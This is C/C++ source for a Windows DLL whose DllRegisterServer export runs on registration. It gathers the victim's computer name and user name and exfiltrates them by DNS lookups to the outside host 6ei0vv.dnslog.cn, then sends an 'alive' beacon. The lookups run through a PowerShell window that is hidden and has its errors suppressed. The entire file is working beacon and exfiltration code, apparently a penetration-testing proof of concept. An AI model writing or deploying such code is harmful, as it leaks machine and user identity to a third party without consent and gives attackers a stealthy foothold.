#include <windows.h>
#include <stdio.h>
#include <string.h>

void SendDns(const char* data, const char* dnslog) {
    char cmd[1024];
    // Resolve-DnsName
    sprintf(cmd,
        "powershell.exe -NoProfile -WindowStyle Hidden -Command \"Resolve-DnsName -Name '%s.%s' -Type A -ErrorAction SilentlyContinue\" > nul 2>&1",
        data, dnslog);
    system(cmd);
}

extern "C" __declspec(dllexport) HRESULT DllRegisterServer(void) {

    // ========== DNS Sample ==========
    const char* dnslog = "6ei0vv.dnslog.cn";
    // =====================================================

    char computerName[MAX_COMPUTERNAME_LENGTH + 1] = {0};
    char userName[256] = {0};
    DWORD size;

    size = sizeof(computerName);
    GetComputerNameA(computerName, &size);

    size = sizeof(userName);
    GetUserNameA(userName, &size);

    char info[512];
    sprintf(info, "CN-%s_User-%s", computerName, userName);

    // remove abnormal character
    for (int i = 0; info[i]; i++) {
        if (info[i] == ' ' || info[i] == '\\' || info[i] == '/') {
            info[i] = '-';
        }
    }

    // Sending Information
    SendDns(info, dnslog);
    SendDns("alive", dnslog);

    return S_OK;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    return TRUE;
}
